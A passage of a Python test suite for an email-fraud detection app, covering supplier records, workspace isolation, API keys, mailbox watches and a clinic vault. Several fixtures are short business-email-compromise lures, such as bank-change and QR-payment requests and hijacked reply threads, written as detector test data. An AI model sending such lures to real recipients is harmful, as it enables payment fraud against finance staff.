    assert "malaria" in page.text and "Malaria RDT" in page.text and "Review" in page.text
    tokens = re.findall(r'name="csrf_token" value="([^"]+)"', page.text)
    r = c.post("/vault/records/%s/clinical" % code, data={"csrf_token": tokens[0], "kind": "visit", "date": "2026-12-16",
              "complaint": "cough", "diagnosis": "chest infection", "plan": "antibiotics"}, follow_redirects=False)
    assert r.status_code == 303 and "Visit" in r.headers["location"]
    page = c.get(r.headers["location"])
    assert "chest infection" in page.text and "Visit note saved" in page.text


def test_supplier_call_sheet_and_call_log(tmp_path):
    import re as _re
    from fastapi.testclient import TestClient
    from hold.web import create_app

    app = create_app(str(tmp_path), online=False)
    anon = TestClient(app)
    tok = _re.search(r'name="csrf_token" value="([^"]+)"', anon.get("/message").text).group(1)
    r = anon.post("/suppliers/add", data={
        "name": "Anon Co", "domain": "anon.com", "email": "a@anon.com",
        "bank": "Zenith Bank", "account": "0123456789", "phone": "0803 555 0199", "csrf_token": tok,
    }, follow_redirects=False)
    assert r.status_code == 303 and r.headers["location"].startswith("/team")

    c = TestClient(app)
    page = c.get("/team")
    tok = _re.search(r'name="csrf_token" value="([^"]+)"', page.text).group(1)
    r = c.post("/team/signup", data={"org_name": "Acme Org", "name": "Owner", "email": "owner@acme.org",
                                      "password": "strongpass1", "csrf_token": tok}, follow_redirects=False)
    assert r.status_code == 303
    page = c.get("/team/suppliers")
    assert "Anon Co" not in page.text
    tok = _re.search(r'name="csrf_token" value="([^"]+)"', page.text).group(1)

    # email is required
    r = c.post("/suppliers/add", data={
        "name": "Acme Supplies", "domain": "acme.com", "email": "",
        "bank": "Zenith Bank", "account": "0123456789", "phone": "0803 555 0199", "csrf_token": tok,
    }, follow_redirects=False)
    assert r.status_code == 303 and "Contact+email+is+required" in r.headers["location"]
    r = c.post("/suppliers/add", data={
        "name": "Acme Supplies", "domain": "acme.com", "email": "not-an-email",
        "bank": "Zenith Bank", "account": "0123456789", "phone": "0803 555 0199", "csrf_token": tok,
    }, follow_redirects=False)
    assert r.status_code == 303 and "valid+contact+email" in r.headers["location"]

    r = c.post("/suppliers/add", data={
        "name": "Acme Supplies", "domain": "acme.com", "email": "accounts@acme.com",
        "bank": "Zenith Bank", "account": "0123456789", "phone": "0803 555 0199", "csrf_token": tok,
    }, follow_redirects=False)
    assert r.status_code == 303 and "Supplier+saved" in r.headers["location"]
    page = c.get(r.headers["location"])
    assert "Supplier saved" in page.text and "0803 555 0199" in page.text
    assert "Log a call" in page.text and "accounts@acme.com" in page.text
    assert "/static/team.js" in page.text
    pdf = c.get("/suppliers/1/call-sheet.pdf")
    assert pdf.status_code == 200 and pdf.content[:4] == b"%PDF" and len(pdf.content) > 1000
    assert pdf.headers["content-type"].startswith("application/pdf")
    r = c.post("/suppliers/1/call-log", data={
        "outcome": "no_change", "notes": "Spoke to Ada at 10:15. No change requested.",
        "case_id": "H-20261215-ABC123", "csrf_token": tok,
    }, follow_redirects=False)
    assert r.status_code == 303 and "Call+logged" in r.headers["location"]
    page = c.get(r.headers["location"]).text
    assert "They sent no request" in page
    assert "Spoke to Ada at 10:15" in page and "H-20261215-ABC123" in page
    r = c.post("/suppliers/1/call-log", data={"outcome": "bogus", "csrf_token": tok}, follow_redirects=False)
    assert r.status_code == 303 and "Choose+a+call+outcome" in r.headers["location"]
    assert c.get("/suppliers/99/call-sheet.pdf").status_code == 404

    # another workspace cannot see or touch this supplier
    other = TestClient(app)
    tok = _re.search(r'name="csrf_token" value="([^"]+)"', other.get("/team").text).group(1)
    r = other.post("/team/signup", data={"org_name": "Other Org", "name": "Other", "email": "other@other.org",
                                          "password": "strongpass1", "csrf_token": tok}, follow_redirects=False)
    assert r.status_code == 303
    other_page = other.get("/team/suppliers").text
    assert "accounts@acme.com" not in other_page and "Spoke to Ada at 10:15" not in other_page
    assert other.get("/suppliers/1/call-sheet.pdf").status_code == 404
    tok_o = _re.search(r'name="csrf_token" value="([^"]+)"', other.get("/team/suppliers").text).group(1)
    r = other.post("/suppliers/1/call-log", data={"outcome": "no_change", "csrf_token": tok_o}, follow_redirects=False)
    assert r.status_code == 404

    tok = _re.search(r'name="csrf_token" value="([^"]+)"', c.get("/team/suppliers").text).group(1)
    r = c.post("/suppliers/1/delete", data={"csrf_token": tok}, follow_redirects=False)
    assert r.status_code == 303
    assert "No suppliers saved" in c.get("/team/suppliers").text


# --- stolen real mailbox and exact-copy checks ---

def test_authenticated_sender_bank_change_is_held(monkeypatch):
    monkeypatch.setattr(dnsauth, "_txt", _fake_txt({
        "acme.com": ["v=spf1 ip4:203.0.113.10/32 -all"],
        "_dmarc.acme.com": ["v=DMARC1; p=reject; rua=mailto:dmarc@acme.com"],
    }))
    import hold.engine as eng
    monkeypatch.setattr(eng, "rdap_info", lambda d: {"ok": False})
    rawmsg = (
        "From: Accounts <accounts@acme.com>\r\n"
        "To: finance@buyer.com\r\n"
        "Subject: Invoice 4471 bank update\r\n"
        "Date: Mon, 01 Dec 2026 10:00:00 +0000\r\n"
        "Message-ID: <t1@acme.com>\r\n"
        "Received: from mail.acme.com ([203.0.113.10]) by mx.buyer.com with ESMTPS\r\n"
        "\r\n"
        "Dear Mr Awoyo, our bank account has changed. Please pay invoice 4471 to account 9876543210 at Zenith Bank.\r\n"
    ).encode()
    r = analyze(rawmsg, suppliers=[], online=True)
    codes = [f["code"] for f in r["findings"]]
    assert r["auth"]["dmarc"]["pass"] is True
    assert "authenticated_bank_change" in codes
    assert r["verdict"] == "HOLD"


def test_sender_mailbox_differs_from_saved_contact():
    suppliers = [{"id": 1, "name": "Acme Supplies", "domain": "acme.com", "email": "accounts@acme.com", "bank": "Zenith Bank", "account": "0123456789"}]
    body = "Dear Mr Awoyo, please pay invoice 4471 to account 0123456789 at Zenith Bank."
    r = analyze(_mail("billing@acme.com", body), suppliers=suppliers, online=False)
    codes = [f["code"] for f in r["findings"]]
    assert "new_mailbox_same_domain" in codes
    assert r["verdict"] == "CHECK"


def test_thread_hijack_and_qr_payment_are_flagged():
    rawmsg = (
        "From: Accounts <accounts@acme.com>\r\n"
        "To: finance@buyer.com\r\n"
        "Subject: Re: Invoice 4471\r\n"
        "In-Reply-To: <old-1@other-company.com>\r\n"
        "References: <old-1@other-company.com>\r\n"
        "Date: Mon, 01 Dec 2026 10:00:00 +0000\r\n"
        "Message-ID: <new@acme.com>\r\n"
        "\r\n"
        "Dear Mr Awoyo, please scan the QR code to pay invoice 4471 today.\r\n"
    ).encode()
    r = analyze(rawmsg, suppliers=[], online=False)
    codes = [f["code"] for f in r["findings"]]
    assert "thread_hijack_domain" in codes
    assert "qr_payment" in codes


def test_fake_reply_prefix_without_thread_headers():
    rawmsg = (
        "From: Accounts <accounts@acme.com>\r\n"
        "To: finance@buyer.com\r\n"
        "Subject: Re: Invoice 4471\r\n"
        "Date: Mon, 01 Dec 2026 10:00:00 +0000\r\n"
        "\r\n"
        "Dear Mr Awoyo, please pay invoice 4471 today.\r\n"
    ).encode()
    r = analyze(rawmsg, suppliers=[], online=False)
    codes = [f["code"] for f in r["findings"]]
    assert "thread_hijack_new" in codes


def test_evidence_and_recall_survive_lost_temp_files(tmp_path):
    """On a host that clears temp files, the case in the database still gives both PDFs."""
    import re as _re
    import shutil
    from fastapi.testclient import TestClient
    from hold.web import create_app

    app = create_app(str(tmp_path), online=False)
    c = TestClient(app)
    home = c.get("/")
    tok = _re.search(r'name="csrf_token" value="([^"]+)"', home.text).group(1)
    eml = raw("real-payment-lure.eml").decode("utf-8", errors="replace")
    r = c.post("/check", data={"raw": eml, "csrf_token": tok}, follow_redirects=False)
    case_id = r.headers["location"].split("/case/")[-1]
    shutil.rmtree(tmp_path / "cases")
    page = c.get("/case/" + case_id)
    assert page.status_code == 200 and "chain valid" in page.text
    pdf = c.get("/case/" + case_id + "/evidence.pdf")
    assert pdf.status_code == 200 and pdf.content[:4] == b"%PDF"
    recall = c.get("/case/" + case_id + "/recall-letter.pdf")
    assert recall.status_code == 200 and recall.content[:4] == b"%PDF"


def test_recall_letter_handles_old_report_shape(tmp_path):
    from io import BytesIO
    from hold.recall import build_recall_letter

    report = {"case_id": "H-OLD-1", "verdict": "CHECK", "score": 15, "payments": ["old"],
              "email": "old", "findings": ["old finding"], "sha256": "abc"}
    buf = BytesIO()
    build_recall_letter(report, buf)
    assert buf.getvalue()[:4] == b"%PDF"


def test_missing_case_recall_letter_shows_a_clear_message(tmp_path):
    from fastapi.testclient import TestClient
    from hold.web import create_app

    c = TestClient(create_app(str(tmp_path), online=False))
    r = c.get("/case/H-NOT-FOUND/recall-letter.pdf")
    assert r.status_code == 404
    assert "Case not found" in r.text
    assert "detail" not in r.text.lower()


def _email_with_image(png_path):
    from email.message import EmailMessage
    m = EmailMessage()
    m["From"] = "Accounts <accounts@acme.com>"
    m["To"] = "finance@buyer.com"
    m["Subject"] = "Invoice 4471"
    m["Date"] = "Tue, 15 Dec 2026 10:00:00 +0000"
    m.set_content("Dear Sir, please find our invoice below.")
    m.add_attachment(Path(png_path).read_bytes(), maintype="image", subtype="png", filename="payment-qr.png")
    return m.as_bytes()


def test_qr_payment_reads_bank_account_and_compares_it():
    fixture = Path(__file__).parent / "fixtures" / "qr-bank.png"
    sup = [{"id": 1, "name": "Acme", "domain": "acme.com", "email": "accounts@acme.com",
            "bank": "Zenith", "account": "9999999999", "phone": ""}]
    rep = analyze(_email_with_image(fixture), suppliers=sup, online=False)
    codes = [f["code"] for f in rep["findings"]]
    assert "qr_payment" in codes and "account_change" in codes
    assert rep["qr_codes"][0]["account"] == "0123456789"
    assert rep["qr_codes"][0]["amount"] == "NGN 250000"
    assert rep["qr_codes"][0]["bank"] == "Zenith Bank"
    assert rep["payments"]["accounts"][0]["account"] == "0123456789"


def test_qr_payment_reads_upi_payee_and_amount():
    fixture = Path(__file__).parent / "fixtures" / "qr-upi.png"
    rep = analyze(_email_with_image(fixture), online=False)
    qr = rep["qr_codes"][0]
    assert qr["kind"] == "payment"
    assert qr["payee"] == "Acme Supplies"
    assert qr["account"] == "acme.supplies@upi"
    assert qr["amount"] == "250000"
    assert any(f["code"] == "qr_payment" and "acme.supplies@upi" in f["detail"] for f in rep["findings"])


# --- cloud team workspace ---

def _csrf(text):
    import re as _re
    return _re.search(r'name="csrf_token" value="([^"]+)"', text).group(1)


def test_team_org_auth_roles_and_limits(tmp_path):
    from hold.team import Team, TeamError

    team = Team(tmp_path, b"k" * 32)
    org, owner = team.create_org("Lagoon Clinic", "Ada Obi", "ada@lagoon.ng", "strongpass1")
    assert org["id"].startswith("ORG-") and org["plan"] == "free"
    assert owner["role"] == "owner"
    user = team.auth("ada@lagoon.ng", "strongpass1")
    assert user and user["org_id"] == org["id"]
    tok = team.session_token(user)
    assert team.user_from_session(tok)["id"] == owner["id"]
    assert team.user_from_session(tok + "x") is None
    analyst = team.add_member(owner, "tunde@lagoon.ng", "Tunde", "analyst", "strongpass2")
    assert analyst["role"] == "analyst"
    with pytest.raises(TeamError):
        team.add_member(owner, "third@lagoon.ng", "Third", "viewer", "strongpass3")
    with pytest.raises(TeamError):
        team.add_member(analyst, "x@lagoon.ng", "X", "viewer", "strongpass4")
    k1 = team.create_api_key(owner, "first")
    assert k1["key"].startswith("hld_")
    assert team.api_key_org(k1["key"])[0]["id"] == org["id"]
    with pytest.raises(TeamError):
        team.create_api_key(owner, "second")
    team.revoke_api_key(owner, k1["id"])
    assert team.api_key_org(k1["key"]) == (None, None)
    team.request_upgrade(owner, "team", "need 10 seats")
    assert team.upgrade_requests(org["id"])[0]["plan"] == "team"
    team.set_plan(org["id"], "team")
    assert team.usage(org["id"])["checks_limit"] == 1000


def test_team_web_signup_check_key_and_isolation(tmp_path, monkeypatch):
    from fastapi.testclient import TestClient
    from hold.web import create_app

    monkeypatch.setenv("HOLD_API_KEY", "master-123")
    app = create_app(str(tmp_path), online=False)
    c = TestClient(app)
    r = c.get("/app")
    assert r.status_code == 200 and "Create your team" in r.text
    tok = _csrf(r.text)
    r = c.post("/app/signup", data={"org_name": "Lagoon Clinic", "name": "Ada Obi", "email": "ada@lagoon.ng", "password": "strongpass1", "csrf_token": tok}, follow_redirects=False)
    assert r.status_code == 303 and r.headers["location"].startswith("/team")
    dash = c.get("/app")
    assert dash.status_code == 200 and "Lagoon Clinic" in dash.text and "Checks today" in dash.text and "0 / 25" in dash.text
    tok = _csrf(dash.text)

    # team supplier scoped to org, hidden from the public suppliers page and other workspaces
    r = c.post("/suppliers/add", data={"name": "Zeta Logistics Ltd", "domain": "zeta.com", "email": "ap@zeta.com", "bank": "Zenith Bank", "account": "0123456789", "csrf_token": tok}, follow_redirects=False)
    assert r.status_code == 303 and r.headers["location"].startswith("/team/suppliers")
    sup = c.get("/team/suppliers")
    assert "Zeta Logistics Ltd" in sup.text and "Team workspace" in sup.text
    assert c.get("/suppliers", follow_redirects=False).headers["location"] == "/team/suppliers"
    other = TestClient(app)
    assert "Zeta Logistics Ltd" not in other.get("/suppliers").text
    assert other.get("/team/suppliers", follow_redirects=False).headers["location"] == "/team"

    # team quick check counts usage, creates alert and protects the case
    up = c.post("/app/check", data={"csrf_token": tok}, files={"file": ("lure.eml", raw("real-payment-lure.eml"), "message/rfc822")}, follow_redirects=False)
    assert up.status_code == 303 and up.headers["location"].startswith("/case/")
    loc = up.headers["location"]
    case_id = loc.rsplit("/", 1)[-1]
    assert c.get(loc).status_code == 200
    assert other.get(loc).status_code == 403
    assert other.get(loc + "/evidence.pdf").status_code == 403
    assert case_id not in c.get("/").text

    # API key scoped to org, expected fields, usage and alert
    created = c.post("/app/keys/create", data={"name": "Finance portal", "csrf_token": tok})
    assert created.status_code == 200 and "hld_" in created.text
    import re as _re
    key = _re.search(r"hld_[A-Za-z0-9_-]+_[A-Za-z0-9_-]+", created.text).group(0)
    r = c.post("/api/v1/check", headers={"x-api-key": key},
               files={"file": ("invoice.eml", raw("real-payment-lure.eml"), "message/rfc822")},
               data={"expected_account": "9999999999", "expected_bank": "GTBank", "expected_domain": "zeta.com"})
    assert r.status_code == 200, r.text
    body = r.json()
    assert body["verdict"] in ("HOLD", "CHECK")
    assert body["checks_left"] == 23 and body["org_id"]
    assert c.get("/app").text.count("/ 25") >= 1
    alerts_page = c.get("/app/alerts")
    assert alerts_page.status_code == 200 and "email:" in alerts_page.text
    assert "Zeta" not in other.get("/app/alerts").text

    # unpriced API key rejected, public master key still works
    assert c.post("/api/v1/check", headers={"x-api-key": "wrong"}, json={"raw": raw("real-payment-lure.eml").decode("utf-8", "replace")}).status_code == 401
    assert other.post("/api/v1/check", headers={"x-api-key": "master-123"}, json={"raw": raw("real-payment-lure.eml").decode("utf-8", "replace")}).status_code == 200

    # settings validation and upgrade request
    bad = c.post("/app/settings", data={"webhook_url": "http://127.0.0.1:9/hook", "csrf_token": tok}, follow_redirects=False)
    assert bad.status_code == 303 and "err=" in bad.headers["location"]
    good = c.post("/app/settings", data={"webhook_url": "https://example.com/hook", "alert_email": "security@lagoon.ng", "csrf_token": tok}, follow_redirects=False)
    assert good.status_code == 303 and "msg=" in good.headers["location"]
    settings_page = c.get("/app/settings")
    assert "mailto:awoyoemmanuel12@gmail.com" in settings_page.text and "Email me" in settings_page.text and ">awoyoemmanuel12@gmail.com<" not in settings_page.text
    assert "Request upgrade" not in settings_page.text
    limits = c.get("/limits")
    assert limits.status_code == 200 and "mailto:awoyoemmanuel12@gmail.com" in limits.text and "Email me" in limits.text and "25 email checks a day" in limits.text
    assert "₦150,000" in limits.text and "₦400,000" in limits.text and "Read the agreement" in limits.text
    assert "$49" not in limits.text and ">awoyoemmanuel12@gmail.com<" not in limits.text
    assert c.get("/pricing", follow_redirects=False).status_code == 303
    assert c.get("/agreement").status_code == 200 and "Emmanuel Awoyo" in c.get("/agreement").text
    inv = c.post("/invoice", data={"org_name": "Lagoon Clinic", "email": "ada@lagoon.ng", "plan": "desk", "csrf_token": _csrf(limits.text)})
    assert inv.status_code == 200 and inv.headers["content-type"].startswith("application/pdf") and inv.content[:4] == b"%PDF"

    # mark alerts read
    read = c.post("/app/alerts/read", data={"csrf_token": tok}, follow_redirects=False)
    assert read.status_code == 303
    assert "Mark all read" not in c.get("/app/alerts").text or "0 unread" in c.get("/app/alerts").text


def test_team_member_permissions_and_free_limits(tmp_path):
    from fastapi.testclient import TestClient
    from hold.web import create_app

    app = create_app(str(tmp_path), online=False)
    owner = TestClient(app)
    r = owner.get("/app")
    tok = _csrf(r.text)
    owner.post("/app/signup", data={"org_name": "Apex Foods", "name": "Owner", "email": "owner@apex.ng", "password": "strongpass1", "csrf_token": tok}, follow_redirects=False)
    tok = _csrf(owner.get("/app").text)
    r = owner.post("/app/members/add", data={"email": "viewer@apex.ng", "name": "Viewer", "role": "viewer", "password": "strongpass2", "csrf_token": tok}, follow_redirects=False)
    assert r.status_code == 303 and "msg=" in r.headers["location"]
    r = owner.post("/app/members/add", data={"email": "third@apex.ng", "name": "Third", "role": "viewer", "password": "strongpass3", "csrf_token": tok}, follow_redirects=False)
    assert "err=" in r.headers["location"]

    viewer = TestClient(app)
    login = _csrf(viewer.get("/app").text)
    r = viewer.post("/app/login", data={"email": "viewer@apex.ng", "password": "strongpass2", "csrf_token": login}, follow_redirects=False)
    assert r.status_code == 303
    vt = _csrf(viewer.get("/app").text)
    r = viewer.post("/suppliers/add", data={"name": "Nope", "csrf_token": vt}, follow_redirects=False)
    assert "msg=Your+role" in r.headers["location"]
    r = viewer.post("/app/keys/create", data={"name": "Nope", "csrf_token": vt}, follow_redirects=False)
    assert "err=" in r.headers["location"]
    r = viewer.post("/app/check", data={"csrf_token": vt}, files={"file": ("lure.eml", raw("real-payment-lure.eml"), "message/rfc822")}, follow_redirects=False)
    assert "err=" in r.headers["location"]

    # free limits: one key, one watch
    assert owner.post("/app/keys/create", data={"name": "k1", "csrf_token": tok}).status_code == 200
    r = owner.post("/app/keys/create", data={"name": "k2", "csrf_token": tok}, follow_redirects=False)
    assert "err=" in r.headers["location"]
    r = owner.post("/app/watches/domain", data={"label": "main", "domain": "apex.ng", "csrf_token": tok}, follow_redirects=False)
    assert "msg=" in r.headers["location"]
    r = owner.post("/app/watches/domain", data={"label": "second", "domain": "apex2.ng", "csrf_token": tok}, follow_redirects=False)
    assert "err=" in r.headers["location"]


def test_team_watches_mailbox_and_domain(tmp_path):
    from hold.team import Team
    from hold.watches import run_watch

    class FakeIMAP:
        def __init__(self, mails):
            self.mails = mails
        def select(self, box):
            return ("OK", [b"1"])
        def uid(self, cmd, *args):
            if cmd == "search":
                return ("OK", [b" ".join(str(k).encode() for k in sorted(self.mails))])
            if cmd == "fetch":
                uid = int(args[0])
                if uid in self.mails:
                    return ("OK", [(b"1 (RFC822)", self.mails[uid])])
            return ("OK", [b""])
        def logout(self):
            return ("BYE", [b""])

    team = Team(tmp_path / "mail", b"m" * 32)
    org, owner = team.create_org("Mail Co", "Owner", "owner@mail.co", "strongpass1")
    hold = Hold(tmp_path / "mail", online=False)
    team.add_mailbox_watch(owner, "Finance inbox", "imap.mail.co", 993, "finance@mail.co", "app-password")
    w = team.watch_raw(team.watchers(org["id"])[0]["id"])
    mails = {7: raw("real-payment-lure.eml"), 8: raw("real-cloud-suspension.eml")}
    res = run_watch(hold, team, org, w, imap_factory=lambda cfg: FakeIMAP(mails))
    assert res["checked"] == 2 and res["alerts"] >= 1
    assert team.watchers(org["id"])[0]["last_status"] == "ok"
    assert team.unread_alerts(org["id"]) >= 1
    assert team.usage(org["id"])["checks_used"] == 2
    w2 = team.watch_raw(w["id"])
    assert '"last_uid": 8' in (w2.get("state") or "")
    res2 = run_watch(hold, team, org, w2, imap_factory=lambda cfg: FakeIMAP(mails))
    assert res2["checked"] == 0

    # domain watch with injected registry lookup
    team2 = Team(tmp_path / "domain", b"d" * 32)
    org2, owner2 = team2.create_org("Domain Co", "Owner", "owner@domain.co", "strongpass1")
    team2.add_domain_watch(owner2, "Main", "example.com")
    wd = team2.watch_raw(team2.watchers(org2["id"])[0]["id"])
    def lookup(name):
        if name == "example.com":
            return {"ok": True, "created": "1995-08-14", "age_days": 11000, "registrar": "IANA"}
        if name == "verify-example.com":
            return {"ok": True, "created": "2026-12-01", "age_days": 14, "registrar": "Test Registrar"}
        return {"ok": False}
    rd = run_watch(hold, team2, org2, wd, lookup=lookup)
    assert rd["new_domains"] == 1
    alerts = team2.alerts(org2["id"])
    assert alerts[0]["severity"] == "high" and "verify-example.com" in alerts[0]["title"]
    rd2 = run_watch(hold, team2, org2, team2.watch_raw(wd["id"]), lookup=lookup)
    assert rd2["new_domains"] == 0


def test_cron_endpoint_secret(tmp_path, monkeypatch):
    from fastapi.testclient import TestClient
    from hold.web import create_app

    monkeypatch.delenv("HOLD_CRON_SECRET", raising=False)
    monkeypatch.delenv("CRON_SECRET", raising=False)
    app = create_app(str(tmp_path), online=False)
    c = TestClient(app)
    assert c.get("/api/cron/watch").status_code == 503
    monkeypatch.setenv("HOLD_CRON_SECRET", "cron-secret-1")
    assert c.get("/api/cron/watch").status_code == 401
    r = c.get("/api/cron/watch?secret=cron-secret-1")
    assert r.status_code == 200 and r.json()["ok"] is True
    assert c.get("/api/cron/watch", headers={"authorization": "Bearer cron-secret-1"}).status_code == 200


def test_team_admin_api_and_email_invoice_cta(tmp_path, monkeypatch):
    from fastapi.testclient import TestClient
    from hold.web import create_app

    monkeypatch.setenv("HOLD_API_KEY", "master-xyz")
    monkeypatch.setenv("HOLD_TEAM_PAYMENT_LINK", "https://pay.example.com/team-49")
    app = create_app(str(tmp_path), online=False)
    c = TestClient(app)
    r = c.get("/app")
    tok = _csrf(r.text)
    c.post("/app/signup", data={"org_name": "Pay Co", "name": "Owner", "email": "owner@pay.co", "password": "strongpass1", "csrf_token": tok}, follow_redirects=False)
    dash = c.get("/app")
    tok = _csrf(dash.text)
    settings = c.get("/app/settings")
    assert "mailto:awoyoemmanuel12@gmail.com" in settings.text and "Email me" in settings.text and ">awoyoemmanuel12@gmail.com<" not in settings.text
    assert "https://pay.example.com/team-49" not in settings.text
    # admin list needs master key
    assert c.get("/api/v1/orgs").status_code == 401
    orgs = c.get("/api/v1/orgs", headers={"x-api-key": "master-xyz"}).json()["orgs"]
    assert len(orgs) == 1 and orgs[0]["name"] == "Pay Co" and orgs[0]["upgrade_requests"] == []
    oid = orgs[0]["id"]
    # activate plan with master key
    r = c.post("/api/v1/orgs/%s/plan" % oid, headers={"x-api-key": "master-xyz"}, json={"plan": "team"})
    assert r.status_code == 200 and r.json()["usage"]["checks_limit"] == 1000
    assert "0 / 1000" in c.get("/app").text
    assert "Team plan" not in c.get("/app").text
    # bad key and unknown plan/org
    assert c.post("/api/v1/orgs/%s/plan" % oid, headers={"x-api-key": "bad"}, json={"plan": "team"}).status_code == 401
    assert c.post("/api/v1/orgs/%s/plan" % oid, headers={"x-api-key": "master-xyz"}, json={"plan": "gold"}).status_code == 400
    assert c.post("/api/v1/orgs/ORG-NOPE/plan", headers={"x-api-key": "master-xyz"}, json={"plan": "team"}).status_code == 404


def test_team_canonical_routes_and_mobile_menu(tmp_path):
    from fastapi.testclient import TestClient
    from hold.web import create_app

    app = create_app(str(tmp_path), online=False)
    c = TestClient(app)
    home = c.get("/")
    assert home.status_code == 200 and 'data-menu-toggle="site-menu"' in home.text and 'id="site-menu"' in home.text and 'href="/cases"' in home.text and 'href="/devices"' in home.text
    r = c.get("/team")
    assert r.status_code == 200 and "Create your team" in r.text
    tok = _csrf(r.text)
    r = c.post("/team/signup", data={"org_name": "Route Co", "name": "Owner", "email": "owner@route.co", "password": "strongpass1", "csrf_token": tok}, follow_redirects=False)
    assert r.status_code == 303 and r.headers["location"].startswith("/team")
    dash = c.get("/team")
    assert dash.status_code == 200 and 'data-menu-toggle="ws-menu"' in dash.text and 'href="/team/suppliers"' in dash.text
    tok = _csrf(dash.text)
    for path in ["/team/suppliers", "/team/watches", "/team/alerts", "/team/members", "/team/keys", "/team/settings", "/limits", "/app"]:
        rr = c.get(path)
        assert rr.status_code == 200, (path, rr.status_code)
        assert "Pricing" not in rr.text
    assert "mailto:awoyoemmanuel12@gmail.com" in c.get("/limits").text and "Email me" in c.get("/limits").text
    home = c.get("/")
    assert 'href="/pricing"' not in home.text and "Pricing" not in home.text and "Team plan" not in home.text
    r = c.post("/suppliers/add", data={"name": "Route Supplier", "domain": "route.com", "email": "route@route.com", "bank": "Zenith", "account": "0123456789", "csrf_token": tok}, follow_redirects=False)
    assert r.status_code == 303 and r.headers["location"].startswith("/team/suppliers")
    page = c.get("/team/suppliers")
    assert page.status_code == 200 and "Route Supplier" in page.text and "Team workspace" in page.text


def test_vault_rejects_bad_clinical_dates_and_explains_duplicate_staff(tmp_path):
    from fastapi.testclient import TestClient
    from hold.vault import Vault
    from hold.web import create_app

    v = Vault(tmp_path)
    v.create_user("admin@clinic.ng", "Admin", "admin", "strongpass1x")
    app = create_app(str(tmp_path), online=False)
    c = TestClient(app)
    r = c.get("/vault/login")
    tok = _csrf(r.text)
    r = c.post("/vault/login", data={"email": "admin@clinic.ng", "password": "strongpass1x", "csrf_token": tok}, follow_redirects=False)
    assert r.status_code == 303
    r = c.get("/vault/records/new")
    tok = _csrf(r.text)
    r = c.post("/vault/records/new", data={"csrf_token": tok, "full_name": "Test Patient", "visit_note": "first"}, follow_redirects=False)
    assert r.status_code == 303
    code = r.headers["location"].rsplit("/", 1)[-1]
    r = c.get("/vault/records/" + code)
    tok = _csrf(r.text)
    bad = c.post("/vault/records/%s/clinical" % code, data={"csrf_token": tok, "kind": "visit", "date": "bad-date", "complaint": "Cough"}, follow_redirects=False)
    assert bad.status_code == 422 and "YYYY-MM-DD" in bad.text
    good = c.post("/vault/records/%s/clinical" % code, data={"csrf_token": tok, "kind": "visit", "date": "2026-12-15", "complaint": "Cough"}, follow_redirects=False)
    assert good.status_code == 303
    audit = c.get("/vault/audit")
    tok = _csrf(audit.text)
    first = c.post("/vault/users", data={"csrf_token": tok, "email": "nurse@clinic.ng", "name": "Nurse", "role": "nurse", "password": "strongpass1x"}, follow_redirects=False)
    assert first.status_code == 303 and "msg=User+added" in first.headers["location"]
    dup = c.post("/vault/users", data={"csrf_token": tok, "email": "nurse@clinic.ng", "name": "Nurse", "role": "nurse", "password": "strongpass1x"}, follow_redirects=False)
    assert dup.status_code == 303 and "err=" in dup.headers["location"]
    page = c.get(dup.headers["location"])
    assert "already has an account" in page.text
    b = c.post("/vault/backup", data={"csrf_token": tok}, follow_redirects=False)
    assert b.status_code == 303


# --- Brevo email ---

def test_mailer_skips_without_key(monkeypatch):
    from hold import mailer
    monkeypatch.delenv("HOLD_BREVO_API_KEY", raising=False)
    out = mailer.send_email("a@example.com", "Hi", "<p>Hi</p>")
    assert out["sent"] is False
    assert "HOLD_BREVO_API_KEY" in out["skipped"]


def test_mailer_posts_to_brevo(monkeypatch):
    from hold import mailer
    monkeypatch.setenv("HOLD_BREVO_API_KEY", "test-key")
    monkeypatch.setenv("HOLD_MAIL_FROM", "sender@example.com")
    seen = {}

    class Resp:
        status_code = 201
        content = b'{"messageId":"<abc@example.com>"}'
        text = ""

        def json(self):
            return {"messageId": "<abc@example.com>"}

    def fake_post(url, json=None, headers=None, timeout=None):
        seen.update({"url": url, "json": json, "headers": headers})
        return Resp()

    monkeypatch.setattr(mailer.httpx, "post", fake_post)
    out = mailer.send_email("a@example.com", "Hi", "<p>Hi</p>", "Hi", ["hold-test"])
    assert out["sent"] is True
    assert out["message_id"] == "<abc@example.com>"
    assert seen["url"] == mailer.BREVO_URL
    assert seen["headers"]["api-key"] == "test-key"
    assert seen["json"]["sender"]["email"] == "sender@example.com"
    assert seen["json"]["to"] == [{"email": "a@example.com"}]
    assert seen["json"]["replyTo"]["email"] == "sender@example.com"
    assert seen["json"]["tags"] == ["hold-test"]


def test_mailer_raises_on_brevo_error(monkeypatch):
    from hold import mailer
    monkeypatch.setenv("HOLD_BREVO_API_KEY", "test-key")

    class Resp:
        status_code = 401
        content = b'{"message":"bad key"}'
        text = '{"message":"bad key"}'

    monkeypatch.setattr(mailer.httpx, "post", lambda *a, **k: Resp())
    try:
        mailer.send_email("a@example.com", "Hi", "<p>Hi</p>")
    except mailer.MailError as exc:
        assert "401" in str(exc)
    else:
        raise AssertionError("MailError not raised")


# --- trusted sender ---

def test_trusted_sender_is_remembered(tmp_path):
    h = Hold(tmp_path, online=False)
    first = h.check(raw("real-payout-lure.eml"), "real-payout-lure.eml")
    assert first["verdict"] in ("HOLD", "CHECK")
    sender = first["email"]["from_addr"]
    h.trust_sender("public", sender)
    second = h.check(raw("real-payout-lure.eml"), "real-payout-lure.eml")
    assert second["verdict"] == "OK"
    assert second["score"] == 0
    assert second["trusted_sender"]["email"] == sender.lower()
    assert "legitimate" in " ".join(second["summary"]).lower()


# --- regression: long body and common platform links ---

def test_long_email_body_still_builds_evidence_pdf(tmp_path):
    body = ("Line of the message with enough words to wrap across the page.\\r\\n" * 120).encode()
    raw_msg = b"From: Test Sender <sender@example.com>\\r\\nTo: a@example.com\\r\\nSubject: Long message\\r\\n\\r\\n" + body
    h = Hold(tmp_path, online=False)
    report = h.check(raw_msg, "long.eml")
    assert report["verdict"] in ("HOLD", "CHECK", "OK")
    assert h.pdf_path(report["case_id"]).exists()
    assert h.pdf_path(report["case_id"]).read_bytes()[:4] == b"%PDF"


def test_links_to_app_stores_and_common_platforms_are_not_a_domain_mismatch():
    from hold import engine
    assert engine._benign_link_domain("play.google.com")
    assert engine._benign_link_domain("itunes.apple.com")
    assert engine._benign_link_domain("linkedin.com")
    assert not engine._benign_link_domain("gtbank-verify-login.example")


# --- file and malware checks ---

def test_link_that_says_pdf_but_downloads_html_is_held():
    from email.message import EmailMessage
    msg = EmailMessage()
    msg["From"] = "Laural Sey <lauralsey@gmail.com>"
